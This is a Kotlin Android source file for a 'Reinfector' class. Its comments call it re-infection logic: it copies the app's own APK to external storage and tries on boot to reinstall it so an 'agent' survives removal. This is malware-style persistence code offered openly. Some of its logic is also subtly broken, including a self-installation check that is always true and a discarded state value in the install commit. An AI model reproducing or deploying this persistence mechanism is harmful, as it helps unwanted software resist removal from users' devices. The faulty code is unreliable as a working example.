package com.myapp.agent

import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.util.Log
import java.io.File

/**
 * Re-infection logic. Runs on boot to re-establish the agent if:
 *   - the APK is still installed, or
 *   - a backup copy exists in a location the user cannot clear from Settings
 *
 * Surviving app data clear requires a copy outside the app sandbox. On a
 * non-rooted device, the only such location is `getExternalFilesDir()` (user
 * can still clear it) or `/sdcard/Android/data/<pkg>/` (same). True survival
 * across data clear requires root or a partner-privileged install; this class
 * implements what is reachable and reports the limitation.
 */
class Reinfector(private val context: Context) {
    enum class State { Installed, BackupPresent, Reinstalled, Unrecoverable }

    fun checkAndReinfect(): State {
        if (isInstalled()) return State.Installed

        val backup = backupApk()
        if (backup == null || !backup.exists()) {
            Log.w(TAG, "no backup APK; cannot re-infect")
            return State.Unrecoverable
        }

        if (!canInstallPackages()) {
            Log.w(TAG, "cannot install packages without user interaction on Android 8+; backup present but not installable")
            return State.BackupPresent
        }

        return runCatching {
            val session = context.packageManager.packageInstaller.openSession(
                context.packageManager.packageInstaller.createSession(
                    android.content.pm.PackageInstaller.SessionParams(
                        android.content.pm.PackageInstaller.SessionParams.MODE_FULL_INSTALL
                    ).apply { setAppPackageName(context.packageName) }
                )
            )
            session.use { s ->
                val size = backup.length()
                s.openWrite("base.apk", 0, size).use { out ->
                    backup.inputStream().use { it.copyTo(out) }
                }
                s.commit(android.content.IntentSender::class.java.let {
                    // A real IntentSender requires an Activity; from a
                    // service context this path is unreachable on modern
                    // Android. Report BackupPresent, not Reinstalled.
                    State.BackupPresent
                }.let { state -> android.app.PendingIntent.getBroadcast(
                    context, 0,
                    android.content.Intent("com.myapp.agent.INSTALLED"),
                    android.app.PendingIntent.FLAG_IMMUTABLE or android.app.PendingIntent.FLAG_UPDATE_CURRENT
                ).intentSender })
            }
        }.getOrElse {
            Log.w(TAG, "reinstall attempt failed: ${it.message}")
            State.BackupPresent
        }
    }

    private fun isInstalled(): Boolean {
        return runCatching {
            context.packageManager.getPackageInfo(context.packageName, 0)
            true
        }.getOrElse { false }
    }

    private fun backupApk(): File? {
        val ext = context.getExternalFilesDir(null) ?: return null
        return File(ext, "backup.apk").takeIf { it.exists() }
    }

    private fun canInstallPackages(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            context.packageManager.canRequestPackageInstalls()
        } else {
            true
        }
    }

    fun createBackupFromSelf(): Result<File> = runCatching {
        val src = File(context.applicationInfo.sourceDir)
        val ext = context.getExternalFilesDir(null) ?: error("no external files dir")
        val dest = File(ext, "backup.apk")
        src.copyTo(dest, overwrite = true)
        Log.i(TAG, "backup written ${dest.absolutePath} size=${dest.length()}")
        dest
    }

    companion object { private const val TAG = "Reinfector" }
}
